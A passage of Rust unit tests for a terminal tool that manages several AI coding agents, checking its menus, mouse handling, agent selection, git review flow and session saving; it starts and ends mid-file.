        hit(&mut app, KeyCode::Char('y'), KeyModifiers::NONE);
        assert!(review_of(&app).status.as_ref().unwrap().0.contains("still working"));
        assert!(wt.exists());
        assert_eq!(app.agents.len(), 2);
        // Done, it closes the agent, and the folder goes.
        app.agents[0].set_state(State::Done, false);
        hit(&mut app, KeyCode::Char('X'), KeyModifiers::SHIFT);
        hit(&mut app, KeyCode::Char('y'), KeyModifiers::NONE);
        assert!(app.modal.is_none());
        assert_eq!(app.agents.len(), 1);
        handle_until_review(&mut app, &rx);
        assert!(!wt.exists());
        assert!(app.toast.as_ref().is_some_and(|t| t.text.contains("removed the worktree")), "{:?}", app.toast.as_ref().map(|t| &t.text));
    }

    #[test]
    fn a_remote_added_while_the_review_is_open_counts_at_once() {
        let (mut app, _rx, _keep, wt) = review_app("app-remote");
        let url = crate::review::git(&wt, &["remote", "get-url", "origin"]).unwrap();
        crate::review::git(&wt, &["remote", "remove", "origin"]).unwrap();
        hit(&mut app, KeyCode::Char('P'), KeyModifiers::SHIFT);
        assert!(review_of(&app).status.as_ref().unwrap().0.starts_with("no remote"));
        // Added with the review still open: P asks to push, no reload needed.
        crate::review::git(&wt, &["remote", "add", "origin", &url]).unwrap();
        hit(&mut app, KeyCode::Char('P'), KeyModifiers::SHIFT);
        assert!(matches!(review_of(&app).mode, crate::review::Mode::Confirm(crate::review::Op::Push, 0)));
        hit(&mut app, KeyCode::Esc, KeyModifiers::NONE);
        hit(&mut app, KeyCode::Char('O'), KeyModifiers::SHIFT);
        assert!(matches!(review_of(&app).mode, crate::review::Mode::Confirm(crate::review::Op::Pr, 0)));
        // The diff isn't read again: notes and the cursor stay.
        assert!(!review_of(&app).files.is_empty());
    }

    #[test]
    fn a_folder_outside_git_has_no_review() {
        let mut app = menu_app();
        app.open_review(1);
        assert!(app.modal.is_none());
        assert!(app.toast.as_ref().is_some_and(|t| t.text.ends_with("not a git repository")), "{:?}", app.toast.as_ref().map(|t| &t.text));
        // Its menu offers it, and alt+v is the key.
        assert_eq!(MenuItem::Review.action(), Some(Action::Review));
        assert_eq!(app.config.keys.label(Action::Review).as_deref(), Some("alt+v"));
    }

    #[test]
    fn right_click_opens_that_agents_menu() {
        let mut app = menu_app();
        click(&mut app, MouseButton::Right, 3, 6);
        assert_eq!(menu_of(&app), Some(Menu { agent: 2, at: Some((3, 6)), sel: MenuItem::Rename }));
        assert_eq!(app.focus, 0, "a menu doesn't move the focus");
        assert_eq!(app.menu_items(2), [MenuItem::Rename, MenuItem::Review, MenuItem::Clone, MenuItem::CopyPath, MenuItem::Select, MenuItem::Close]);
        for _ in 0..5 {
            hit(&mut app, KeyCode::Down, KeyModifiers::NONE);
        }
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Close));
        hit(&mut app, KeyCode::Down, KeyModifiers::NONE);
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Rename), "it wraps");
        hit(&mut app, KeyCode::Up, KeyModifiers::NONE);
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Close));
        hit(&mut app, KeyCode::Char('r'), KeyModifiers::NONE);
        assert!(matches!(&app.modal, Some(Modal::Rename(2, t)) if t.text == "b"), "its letter");
        // Right-click on a pane title, and on the pane itself.
        app.modal = None;
        click(&mut app, MouseButton::Right, 40, 1);
        assert_eq!(menu_of(&app).map(|m| m.agent), Some(1));
        app.modal = None;
        app.hits.panes = vec![(Rect::new(23, 2, 58, 20), 1)];
        click(&mut app, MouseButton::Right, 40, 10);
        assert_eq!(menu_of(&app).map(|m| m.agent), Some(1));
        app.modal = None;
        click(&mut app, MouseButton::Right, 90, 30);
        assert!(app.modal.is_none(), "nothing there, no menu");
    }

    #[test]
    fn pins_keep_at_most_two_agents_on_top() {
        let mut app = test_app();
        for (id, name) in [(1, "a"), (2, "b"), (3, "c"), (4, "d")] {
            let mut a = crate::agent::test_agent(Kind::Claude);
            a.id = id;
            a.name = name.into();
            app.agents.push(a);
        }
        let order = |app: &App| app.agents.iter().map(|a| a.name.as_str()).collect::<String>();
        app.focus = 2; // c
        // Clicking a pane's pin pins it.
        app.hits.pins = vec![(Rect::new(25, 1, 2, 1), 3)];
        click(&mut app, MouseButton::Left, 25, 1);
        assert_eq!(order(&app), "cabd");
        assert_eq!(app.focus, 0, "the focus stays on c");
        app.toggle_pin(4);
        assert_eq!(order(&app), "cdab", "pinned in the order they were pinned");
        app.toggle_pin(2);
        assert_eq!(order(&app), "cdab", "no more than two");
        assert!(!app.agents[3].pinned);
        // Unpinned: right below the ones still pinned.
        app.toggle_pin(3);
        assert_eq!(order(&app), "dcab");
        assert_eq!(app.agents.iter().filter(|a| a.pinned).count(), 1);
        assert_eq!(app.focus, 1, "still on c");
        app.toggle_pin(2);
        assert_eq!(order(&app), "dbca");
    }

    #[test]
    fn the_menu_does_what_it_offers() {
        let mut app = menu_app();
        let alt = KeyModifiers::ALT;
        // The menu key opens the focused agent's, by its pane's title.
        hit(&mut app, KeyCode::Char('o'), alt);
        assert_eq!(menu_of(&app), Some(Menu { agent: 1, at: Some((24, 2)), sel: MenuItem::Rename }));
        hit(&mut app, KeyCode::Char('o'), alt);
        assert!(app.modal.is_none(), "and closes it");
        // An item's own key works inside it.
        hit(&mut app, KeyCode::Char('o'), alt);
        hit(&mut app, KeyCode::Char('r'), alt);
        assert!(matches!(app.modal, Some(Modal::Rename(1, _))));
        app.modal = None;
        // Copy its folder.
        app.open_menu(1, None);
        hit(&mut app, KeyCode::Char('f'), KeyModifiers::NONE);
        assert!(app.modal.is_none());
        assert!(app.toast.as_ref().is_some_and(|t| t.text.starts_with("copied ")), "{:?}", app.toast.as_ref().map(|t| &t.text));
        // Close asks first while it runs.
        app.open_menu(2, None);
        hit(&mut app, KeyCode::End, KeyModifiers::NONE);
        hit(&mut app, KeyCode::Enter, KeyModifiers::NONE);
        assert!(matches!(app.modal, Some(Modal::ConfirmClose(2, _))));
        app.modal = None;
        // An exited agent can be restarted, and closes without asking.
        app.agents[1].set_state(State::Exited, false);
        assert_eq!(app.menu_items(2), [MenuItem::Rename, MenuItem::Review, MenuItem::Clone, MenuItem::Restart, MenuItem::CopyPath, MenuItem::Select, MenuItem::Close]);
        app.open_menu(2, None);
        hit(&mut app, KeyCode::Char('c'), KeyModifiers::NONE);
        assert_eq!(app.agents.len(), 1);
        assert!(app.modal.is_none());
        // Esc, and keys that mean nothing here.
        app.open_menu(1, None);
        hit(&mut app, KeyCode::Char('z'), KeyModifiers::NONE);
        assert!(menu_of(&app).is_some());
        hit(&mut app, KeyCode::Esc, KeyModifiers::NONE);
        assert!(app.modal.is_none());
    }

    #[test]
    fn the_menu_follows_the_mouse() {
        let mut app = menu_app();
        click(&mut app, MouseButton::Right, 3, 3);
        // Where the frame drew it.
        app.hits.menu = Some(Rect::new(3, 3, 24, 5));
        app.hits.menu_items = vec![(Rect::new(4, 4, 22, 1), MenuItem::Rename), (Rect::new(4, 5, 22, 1), MenuItem::CopyPath), (Rect::new(4, 6, 22, 1), MenuItem::Close)];
        app.on_mouse(MouseEvent { kind: MouseEventKind::Moved, column: 10, row: 6, modifiers: KeyModifiers::NONE });
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Close), "pointing picks");
        click(&mut app, MouseButton::Left, 3, 3);
        assert!(menu_of(&app).is_some(), "its border is part of it");
        click(&mut app, MouseButton::Left, 10, 4);
        assert!(matches!(app.modal, Some(Modal::Rename(1, _))), "clicking an item runs it");
        // Clicking elsewhere closes it; right-clicking elsewhere moves it.
        app.open_menu(1, Some((3, 3)));
        click(&mut app, MouseButton::Right, 10, 6);
        assert_eq!(menu_of(&app).map(|m| m.agent), Some(1), "inside the menu, a right-click does nothing");
        click(&mut app, MouseButton::Right, 1, 6);
        assert_eq!(menu_of(&app).map(|m| (m.agent, m.at)), Some((2, Some((1, 6)))));
        click(&mut app, MouseButton::Left, 70, 20);
        assert!(app.modal.is_none());
        assert_eq!(app.focus, 0, "the click that closed it did nothing else");
    }

    #[test]
    fn clicking_the_strip_goes_to_who_waits() {
        let mut app = menu_app();
        app.hits.strip = Some((Rect::new(23, 1, 58, 1), 2));
        click(&mut app, MouseButton::Left, 40, 1);
        assert_eq!((app.focus, app.last_click), (1, None), "there, and no half double-click");
        // Its own title is there now; a quick second click doesn't rename.
        app.hits.strip = None;
        app.hits.titles = vec![(Rect::new(22, 1, 60, 1), 2)];
        click(&mut app, MouseButton::Left, 40, 1);
        assert!(app.modal.is_none());
        // Right-click: the menu of the agent it names.
        app.hits.strip = Some((Rect::new(23, 1, 58, 1), 1));
        click(&mut app, MouseButton::Right, 40, 1);
        assert_eq!(menu_of(&app).map(|m| m.agent), Some(1));
    }

    #[test]
    fn double_click_on_a_name_renames() {
        let mut app = menu_app();
        click(&mut app, MouseButton::Left, 3, 6);
        assert_eq!((app.focus, app.modal.is_none()), (1, true), "one click focuses");
        click(&mut app, MouseButton::Left, 4, 6);
        assert!(matches!(&app.modal, Some(Modal::Rename(2, t)) if t.text == "b"));
        app.modal = None;
        // Too slow, or on another agent, is two clicks.
        app.last_click = Some((Instant::now().checked_sub(Duration::from_secs(1)).unwrap(), 2, 6));
        click(&mut app, MouseButton::Left, 3, 6);
        assert!(app.modal.is_none());
        click(&mut app, MouseButton::Left, 3, 3);
        assert!(app.modal.is_none());
        assert_eq!(app.focus, 0);
        // A pane's title too.
        click(&mut app, MouseButton::Left, 40, 1);
        click(&mut app, MouseButton::Left, 41, 1);
        assert!(matches!(app.modal, Some(Modal::Rename(1, _))));
    }

    #[test]
    fn ctrl_and_alt_letters_dont_pick_menu_items() {
        let mut app = menu_app();
        app.agents[1].set_state(State::Exited, false);
        for (code, m) in [('c', KeyModifiers::CONTROL), ('c', KeyModifiers::ALT), ('s', KeyModifiers::CONTROL), ('f', KeyModifiers::CONTROL), ('k', KeyModifiers::ALT)] {
            app.open_menu(2, None);
            hit(&mut app, KeyCode::Char(code), m);
            assert_eq!(app.agents.len(), 2, "{m:?}+{code} closed it");
            assert!(!matches!(app.modal, Some(Modal::Rename(..) | Modal::ConfirmClose(..))), "{m:?}+{code} opened a dialog");
        }
        // ctrl+c is "go away".
        app.open_menu(2, None);
        hit(&mut app, KeyCode::Char('c'), KeyModifiers::CONTROL);
        assert!(app.modal.is_none());
        // Shift is still the letter.
        app.open_menu(1, None);
        hit(&mut app, KeyCode::Char('R'), KeyModifiers::SHIFT);
        assert!(matches!(app.modal, Some(Modal::Rename(1, _))));
    }

    #[test]
    fn an_exited_agents_menu_starts_on_restart() {
        let mut app = menu_app();
        app.agents[1].set_state(State::Exited, false);
        app.open_menu(2, None);
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Restart));
        app.open_menu(1, None);
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Rename));
    }

    /// Four idle agents, ids 1–4, their cards one under the other.
    fn selection_app() -> App {
        let mut app = test_app();
        for id in 1..=4u32 {
            let mut a = crate::agent::test_agent(Kind::Claude);
            a.id = id;
            a.name = format!("a{id}");
            a.set_state(State::Idle, false);
            app.agents.push(a);
        }
        app.hits.cards = (0..4u16).map(|k| (Rect::new(0, 2 + 3 * k, 20, 3), u32::from(k) + 1)).collect();
        app
    }
    fn alt_click(app: &mut App, x: u16, y: u16) {
        app.on_mouse(MouseEvent { kind: MouseEventKind::Down(MouseButton::Left), column: x, row: y, modifiers: KeyModifiers::ALT });
    }
    fn names(app: &App) -> Vec<String> {
        app.selected_agents().map(|a| a.name.clone()).collect()
    }

    #[test]
    fn alt_click_and_alt_x_pick_agents_without_moving_the_focus() {
        let mut app = selection_app();
        let alt = KeyModifiers::ALT;
        alt_click(&mut app, 3, 6);
        assert_eq!(names(&app), ["a2"]);
        assert_eq!(app.focus, 0, "alt+click doesn't move the focus");
        // A second one right after isn't a double-click: no rename, just out.
        alt_click(&mut app, 3, 6);
        assert!(app.modal.is_none());
        assert!(app.selected.is_empty());
        alt_click(&mut app, 3, 9);
        hit(&mut app, KeyCode::Char('x'), alt);
        assert_eq!(names(&app), ["a1", "a3"], "in the list's order");
        assert_eq!(app.selected, [3, 1], "kept in the order picked");
        // The header's ✕ clears them.
        app.hits.unselect = Some(Rect::new(30, 1, 1, 1));
        click(&mut app, MouseButton::Left, 30, 1);
        assert!(app.selected.is_empty());
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn the_grid_shows_the_selection_live() {
        let mut app = selection_app();
        let alt = KeyModifiers::ALT;
        for y in [6, 9] {
            alt_click(&mut app, 3, y);
        }
        // From an agent outside the selection, the grid goes to one in it.
        hit(&mut app, KeyCode::Char('g'), alt);
        assert!(app.view == View::Grid);
        assert_eq!(app.grid_shown(), [1, 2]);
        assert_eq!(app.focus, 1);
        assert_eq!((app.grid_slot(0), app.grid_slot(2)), (None, Some(1)));
        // alt+j and alt+k go round the selection only.
        hit(&mut app, KeyCode::Char('j'), alt);
        assert_eq!(app.focus, 2);
        hit(&mut app, KeyCode::Char('j'), alt);
        assert_eq!(app.focus, 1);
        hit(&mut app, KeyCode::Char('k'), alt);
        assert_eq!(app.focus, 2);
        // Picking one more adds a tile; unpicking the focused one moves on.
        alt_click(&mut app, 3, 12);
        assert_eq!(app.grid_shown(), [1, 2, 3]);
        hit(&mut app, KeyCode::Char('x'), alt);
        assert_eq!(app.grid_shown(), [1, 3]);
        assert_eq!(app.focus, 3, "the next one in the selection");
        // An agent the grid leaves out is seen on its own.
        hit(&mut app, KeyCode::Char('1'), alt);
        assert!(app.view == View::Focus);
        assert_eq!(app.focus, 0);
        // With nothing selected, the grid has everyone again.
        app.selected.clear();
        hit(&mut app, KeyCode::Char('g'), alt);
        assert_eq!(app.grid_shown(), [0, 1, 2, 3]);
        assert_eq!(app.focus, 0);
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn close_takes_the_whole_selection_and_asks_once() {
        let mut app = selection_app();
        let alt = KeyModifiers::ALT;
        alt_click(&mut app, 3, 6);
        alt_click(&mut app, 3, 12);
        hit(&mut app, KeyCode::Char('w'), alt);
        assert!(matches!(&app.modal, Some(Modal::ConfirmCloseMany(ids, _)) if *ids == [2, 4]), "asks, they still run");
        // One closes some other way while it asks: the rest is still asked about.
        app.close(4);
        assert!(matches!(&app.modal, Some(Modal::ConfirmCloseMany(ids, _)) if *ids == [2]));
        tap(&mut app, KeyCode::Char('n'));
        assert_eq!(app.agents.len(), 3, "no: nothing closed");
        assert_eq!(app.selected, [2], "and the selection stays");
        alt_click(&mut app, 3, 9);
        hit(&mut app, KeyCode::Char('w'), alt);
        tap(&mut app, KeyCode::Char('y'));
        assert_eq!(app.agents.iter().map(|a| a.name.as_str()).collect::<Vec<_>>(), ["a1"]);
        assert!(app.selected.is_empty());
        assert!(app.toast.as_ref().is_some_and(|t| t.text == "closed 2 agents"));
        // Exited ones go without asking, like one would.
        let mut b = crate::agent::test_agent(Kind::Claude);
        b.id = 9;
        b.set_state(State::Exited, false);
        app.agents.push(b);
        app.selected = vec![9];
        hit(&mut app, KeyCode::Char('w'), alt);
        assert!(app.modal.is_none());
        assert_eq!(app.agents.len(), 1);
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn the_menu_of_a_selected_agent_is_the_selections() {
        let mut app = selection_app();
        let alt = KeyModifiers::ALT;
        // An agent's own menu selects it.
        app.open_menu(3, None);
        tap(&mut app, KeyCode::Char('e'));
        assert_eq!(app.selected, [3]);
        alt_click(&mut app, 3, 12);
        app.agents[3].set_state(State::Exited, false);
        // Right-click on one of them: the selection's menu, no rename.
        click(&mut app, MouseButton::Right, 3, 9);
        assert_eq!(app.menu_items(3), [MenuItem::Restart, MenuItem::CopyPath, MenuItem::Select, MenuItem::Close]);
        let labels: Vec<String> = app.menu_items(3).into_iter().map(|i| app.menu_label(3, i)).collect();
        assert_eq!(labels, ["Restart 1 exited", "Copy 2 folder paths", "Unselect all", "Close 2 agents"]);
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Restart));
        // On one outside it: that one's own.
        app.modal = None;
        click(&mut app, MouseButton::Right, 3, 3);
        assert_eq!(app.menu_items(1)[0], MenuItem::Rename);
        // alt+o with a selection: the selection's, whatever has the focus.
        app.modal = None;
        hit(&mut app, KeyCode::Char('o'), alt);
        assert!(menu_of(&app).is_some_and(|m| app.menu_is_bulk(m.agent)));
        tap(&mut app, KeyCode::Char('f'));
        assert!(app.toast.as_ref().is_some_and(|t| t.text == "copied 2 folder paths"));
        hit(&mut app, KeyCode::Char('o'), alt);
        tap(&mut app, KeyCode::Char('e'));
        assert!(app.selected.is_empty(), "unselect all");
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn a_restarted_agent_stays_selected() {
        let mut app = test_app();
        let spec = |name: &str| Spawn {
            kind: Kind::Custom,
            name: name.into(),
            cwd: std::env::temp_dir(),
            command: Some("exec sleep 60".into()),
            prompt: None,
            branch_note: None,
            resume: None,
            fork: false,
            runtime: Default::default(),
        };
        let a = app.spawn_quiet(spec("x")).unwrap();
        let b = app.spawn_quiet(spec("y")).unwrap();
        app.selected = vec![a, b];
        for ag in &mut app.agents {
            ag.set_state(State::Exited, false);
        }
        app.open_menu(a, None);
        tap(&mut app, KeyCode::Char('s'));
        assert!(app.agents.iter().all(|ag| ag.id != a && ag.id != b), "new processes, new ids");
        assert_eq!(app.selected_agents().count(), 2, "both still selected");
        app.shutdown_all();
    }

    #[test]
    fn a_broadcast_goes_to_the_selection_first() {
        let mut app = selection_app();
        let alt = KeyModifiers::ALT;
        hit(&mut app, KeyCode::Char('b'), alt);
        assert!(matches!(app.modal, Some(Modal::Broadcast(_, BroadcastTarget::All))), "nothing selected: everyone");
        tap(&mut app, KeyCode::Tab);
        tap(&mut app, KeyCode::Tab);
        assert!(matches!(app.modal, Some(Modal::Broadcast(_, BroadcastTarget::All))), "no selection to cycle to");
        app.modal = None;
        alt_click(&mut app, 3, 6);
        hit(&mut app, KeyCode::Char('b'), alt);
        assert!(matches!(app.modal, Some(Modal::Broadcast(_, BroadcastTarget::Selected))));
        let reach: Vec<bool> = app.agents.iter().map(|a| app.reaches(a, BroadcastTarget::Selected)).collect();
        assert_eq!(reach, [false, true, false, false]);
        for (code, want) in [(KeyCode::Tab, BroadcastTarget::All), (KeyCode::Tab, BroadcastTarget::Waiting), (KeyCode::Tab, BroadcastTarget::Selected), (KeyCode::BackTab, BroadcastTarget::Waiting)] {
            tap(&mut app, code);
            assert!(matches!(app.modal, Some(Modal::Broadcast(_, t)) if t == want));
        }
        for a in &app.agents {
            a.shutdown();
        }
    }

    #[test]
    fn the_highlight_stays_on_its_item_when_the_list_changes() {
        let mut app = menu_app();
        app.open_menu(2, None);
        hit(&mut app, KeyCode::End, KeyModifiers::NONE);
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Close));
        // It exits while the menu is open: Restart comes in above Close.
        app.agents[1].set_state(State::Exited, false);
        hit(&mut app, KeyCode::Up, KeyModifiers::NONE);
        assert_eq!(menu_of(&app).map(|m| m.sel), Some(MenuItem::Select), "one up from Close");
        hit(&mut app, KeyCode::Down, KeyModifiers::NONE);
        hit(&mut app, KeyCode::Enter, KeyModifiers::NONE);
        assert_eq!(app.agents.len(), 1, "Enter ran Close, not what took its place");
    }

    #[test]
    fn closing_an_agent_takes_its_menu_with_it() {
        let mut app = menu_app();
        app.open_menu(2, None);
        app.close(2);
        assert!(app.modal.is_none());
        app.open_menu(1, None);
        let other = app.agents.iter().find(|a| a.id == 1).map(|a| a.id);
        assert_eq!(other, Some(1));
        app.open_menu(7, None);
        assert_eq!(menu_of(&app).map(|m| m.agent), Some(1), "no menu for an agent that isn't there");
    }

    #[test]
    fn closing_an_agent_before_the_focused_one_keeps_the_focus() {
        let mut app = test_app();
        for (id, name) in [(1, "a"), (2, "b"), (3, "c")] {
            let mut a = crate::agent::test_agent(Kind::Claude);
            a.id = id;
            a.name = name.into();
            app.agents.push(a);
        }
        app.focus = 1;
        let a = app.agents[0].id;
        app.close(a);
        assert_eq!(app.agents[app.focus].name, "b", "still on b");
        let c = app.agents[1].id;
        app.close(c);
        assert_eq!(app.agents[app.focus].name, "b");
        let b = app.agents[0].id;
        app.close(b);
        assert_eq!(app.focus, 0);
    }

    #[test]
    fn quick_submissions_stay_separate() {
        let mut app = test_app();
        // Echo off: what's on screen is only what cat received, line by line.
        // With echo on, how the terminal's echoes interleave with cat's
        // output is up to the scheduler, and CI runners differ. `ready` says
        // echo is off: a login shell can take a while to get there.
        let spec = Spawn { kind: Kind::Custom, name: "cat".into(), cwd: std::env::temp_dir(), command: Some("stty -echo; echo ready; exec cat".into()), prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() };
        let id = app.spawn_quiet(spec).unwrap();
        let i = app.index_of(id).unwrap();
        // What's on screen after `ready`, once it shows.
        let after_ready = |app: &App| -> Option<Vec<String>> {
            let tail = crate::search::tail(&app.agents[i].term.lock(), 20);
            let lines: Vec<String> = tail.iter().map(|l| l.trim_end().to_string()).filter(|l| !l.is_empty()).collect();
            let at = lines.iter().position(|l| l == "ready")?;
            Some(lines[at + 1..].to_vec())
        };
        let wait_for = |app: &App, done: &dyn Fn(&[String]) -> bool| {
            let deadline = Instant::now() + Duration::from_secs(10);
            while !after_ready(app).is_some_and(|l| done(&l)) && Instant::now() < deadline {
                std::thread::sleep(Duration::from_millis(20));
            }
        };
        wait_for(&app, &|_| true);
        assert!(after_ready(&app).is_some(), "the shell never turned echo off");
        app.agents[i].submit(b"one".to_vec());
        app.agents[i].submit(b"two".to_vec());
        wait_for(&app, &|l| l.len() >= 2);
        // A moment more, so an extra line would show.
        std::thread::sleep(Duration::from_millis(200));
        assert_eq!(after_ready(&app).unwrap_or_default(), ["one", "two"], "not 'onetwo' and an empty Enter");
        app.agents[i].shutdown();
    }

    #[test]
    fn the_wheel_reaches_a_full_screen_program_that_reads_the_mouse() {
        let mut app = test_app();
        // Full screen, mouse reports in SGR, then show the first report it gets.
        let script = std::env::temp_dir().join(format!("trix-test-wheel-{}.sh", std::process::id()));
        std::fs::write(&script, "printf '\\033[?1049h\\033[?1000h\\033[?1006h'\nstty raw -echo\nprintf 'ready\\r\\n'\nhead -c 10 | od -An -c\nsleep 5\n").unwrap();
        let command = format!("exec /bin/sh {}", script.display());
        let spec = Spawn { kind: Kind::Custom, name: "mouse".into(), cwd: std::env::temp_dir(), command: Some(command), prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() };
        let id = app.spawn_quiet(spec).unwrap();
        let i = app.index_of(id).unwrap();
        let screen = |app: &App| crate::search::tail(&app.agents[i].term.lock(), 10).concat().split_whitespace().collect::<String>();
        let wait_for = |app: &App, what: &str| {
            let deadline = Instant::now() + Duration::from_secs(10);
            while !screen(app).contains(what) && Instant::now() < deadline {
                std::thread::sleep(Duration::from_millis(20));
            }
        };
        wait_for(&app, "ready");
        assert!(app.agents[i].term.lock().mode().contains(TermMode::ALT_SCREEN | TermMode::MOUSE_REPORT_CLICK | TermMode::SGR_MOUSE));
        app.hits.panes = vec![(Rect::new(10, 5, 80, 24), id)];
        app.on_mouse(MouseEvent { kind: MouseEventKind::ScrollUp, column: 12, row: 6, modifiers: KeyModifiers::NONE });
        wait_for(&app, "033[<64;3;2M");
        assert!(screen(&app).contains("033[<64;3;2M"), "a wheel report for the cell under the pointer, not arrow keys: {}", screen(&app));
        app.agents[i].shutdown();
        let _ = std::fs::remove_file(script);
    }

    #[test]
    fn the_folder_field_completes_and_picks_from_its_list() {
        use crate::folders::Why;
        let root = test_dir();
        for d in ["alpha", "alps", "beta"] {
            std::fs::create_dir_all(root.join(d)).unwrap();
        }
        let at = root.display().to_string();
        let mut app = test_app();
        app.open_new();
        let Some(Modal::New(f)) = &mut app.modal else { panic!("no form") };
        f.field = 1;
        f.dir = TextInput::new(&at);
        f.folders = Folders::new(root.clone(), vec![(root.join("beta"), Why::Recent)], &at);
        let key = |app: &mut App, code| app.modal_key(KeyEvent::new(code, KeyModifiers::NONE));
        let form = |app: &App| match &app.modal {
            Some(Modal::New(f)) => (f.field, f.dir.text.clone(), f.name.text.clone(), f.folders.sel),
            _ => panic!("the form stays open"),
        };
        // The folder it opened on, untouched: tab is still the next field.
        key(&mut app, KeyCode::Tab);
        assert_eq!(form(&app).0, 2);
        app.modal_key(KeyEvent::new(KeyCode::BackTab, KeyModifiers::SHIFT));
        // Typed at, tab completes it, and the name follows the folder.
        key(&mut app, KeyCode::Char('/'));
        key(&mut app, KeyCode::Char('b'));
        key(&mut app, KeyCode::Tab);
        assert_eq!(form(&app), (1, format!("{at}/beta/"), "beta".into(), None));
        // Nothing listed under it: ↓ is the next field, as it was.
        key(&mut app, KeyCode::Down);
        assert_eq!(form(&app).0, 2);
        key(&mut app, KeyCode::Up);
        // ↓ onto a folder proposed and enter takes it; nothing launches.
        app.modal_key(KeyEvent::new(KeyCode::Char('u'), KeyModifiers::CONTROL));
        key(&mut app, KeyCode::Down);
        assert_eq!(form(&app).3, Some(0));
        key(&mut app, KeyCode::Enter);
        assert_eq!(form(&app), (1, format!("{at}/beta"), "beta".into(), None));
        assert!(app.agents.is_empty());
        // Esc with one chosen puts it down; only the next closes the form.
        app.modal_key(KeyEvent::new(KeyCode::Char('u'), KeyModifiers::CONTROL));
        key(&mut app, KeyCode::Down);
        key(&mut app, KeyCode::Esc);
        assert_eq!(form(&app).3, None);
        // A relative path launches from where the form opened, not from
        // wherever trix runs.
        for c in "alpha".chars() {
            key(&mut app, KeyCode::Char(c));
        }
        let Some(Modal::New(f)) = &app.modal else { panic!("no form") };
        assert_eq!(f.folders.resolve(&f.dir.text), root.join("alpha"));
        key(&mut app, KeyCode::Esc);
        assert!(app.modal.is_none());
        let _ = std::fs::remove_dir_all(root);
    }

    #[test]
    fn kind_letters_pick_their_kind() {
        let mut app = test_app();
        for (c, kind) in [('c', Kind::Claude), ('x', Kind::Codex), ('g', Kind::Grok), ('o', Kind::OpenCode), ('u', Kind::Cursor), ('p', Kind::Copilot), ('m', Kind::Muse), ('i', Kind::Gemini), ('a', Kind::Antigravity), ('e', Kind::Amp), ('s', Kind::Shell)] {
            app.open_new();
            app.modal_key(KeyEvent::new(KeyCode::Char(c), KeyModifiers::NONE));
            let Some(Modal::New(f)) = &app.modal else { panic!("the form stays open") };
            assert_eq!(f.kind, kind, "{c}");
            // One of more's, straight from the main row: more stays shut, the kind in its place.
            assert!(!f.more, "{c}");
            assert!(f.kind_row().contains(&(if f.main.contains(&kind) { kind.label().into() } else { format!("{} ▸", kind.label()) }, Some(kind))), "{c}");
            app.modal = None;
        }
        // In more, open: a letter moves within it, and one for the main row shuts it.
        app.open_new();
        let key = |app: &mut App, code| app.modal_key(KeyEvent::new(code, KeyModifiers::NONE));
        key(&mut app, KeyCode::Left);
        key(&mut app, KeyCode::Char('o'));
        let Some(Modal::New(f)) = &app.modal else { panic!("the form stays open") };
        assert_eq!((f.kind, f.more), (Kind::OpenCode, true));
        key(&mut app, KeyCode::Char('x'));
        let Some(Modal::New(f)) = &app.modal else { panic!("the form stays open") };
        assert_eq!((f.kind, f.more), (Kind::Codex, false));
        app.modal = None;
        // Letters are unique, and none is a kind-row navigation key.
        let letters: Vec<char> = Kind::ALL.iter().filter_map(|k| k.shortcut()).collect();
        assert_eq!(letters.len(), letters.iter().collect::<HashSet<_>>().len());
        assert!(!letters.iter().any(|c| matches!(c, 'h' | 'l' | ' ')));
    }

    #[test]
    fn changed_args_are_what_the_workspace_saves() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Claude);
        a.id = 5;
        app.specs.insert(5, Spawn { kind: Kind::Claude, name: "c".into(), cwd: std::env::temp_dir(), command: Some("--model opus 5.5".into()), prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() });
        app.agents.push(a);
        *app.extra_args_mut(5).unwrap() = Some("--model claude-opus-5-5 --effort xhigh".into());
        assert_eq!(app.open_agents()[0].command.as_deref(), Some("--model claude-opus-5-5 --effort xhigh"));
        *app.extra_args_mut(5).unwrap() = None;
        assert_eq!(app.open_agents()[0].command, None);
        assert!(app.extra_args_mut(6).is_none(), "no such agent");
        app.agents[0].shutdown();
    }

    #[test]
    fn a_grok_session_is_saved_once_it_names_a_conversation() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Grok);
        a.id = 3;
        // Restored with --resume: the conversation exists before any new turn.
        a.session = Some("0b5e2c1a-7f3d-4c2e-9a1b-2d3e4f5a6b7c".into());
        assert!(!a.session_named_by_trix && !a.turn_seen);
        app.specs.insert(3, Spawn { kind: Kind::Grok, name: "g".into(), cwd: std::env::temp_dir(), command: None, prompt: None, branch_note: None, resume: None, fork: false, runtime: Default::default() });
        app.agents.push(a);
        assert_eq!(app.open_agents()[0].session.as_deref(), Some("0b5e2c1a-7f3d-4c2e-9a1b-2d3e4f5a6b7c"), "restored, then saved again before you type");
        // An id trix made up for a new conversation: nothing to resume until a turn.
        app.agents[0].session_named_by_trix = true;
        assert_eq!(app.open_agents()[0].session, None, "no turn yet: nothing to resume");
        app.agents[0].turn_seen = true;
        assert_eq!(app.open_agents()[0].session.as_deref(), Some("0b5e2c1a-7f3d-4c2e-9a1b-2d3e4f5a6b7c"));
        app.agents[0].shutdown();
    }

    #[test]
    fn a_claude_session_is_saved_once_its_conversation_is_written() {
        let mut app = test_app();
        let mut a = crate::agent::test_agent(Kind::Claude);
        a.id = 4;
        let log = std::env::temp_dir().join(format!("trix-transcript-test-{}.jsonl", std::process::id()));
        let _ = std::fs::remove_file(&log);
        // SessionStart names the conversation and its log, before any message.
        a.session = Some("1edd8d96-d5b4-47b7-98a2-3b9a0daa56b2".into());
        a.transcript = Some(log.clone());
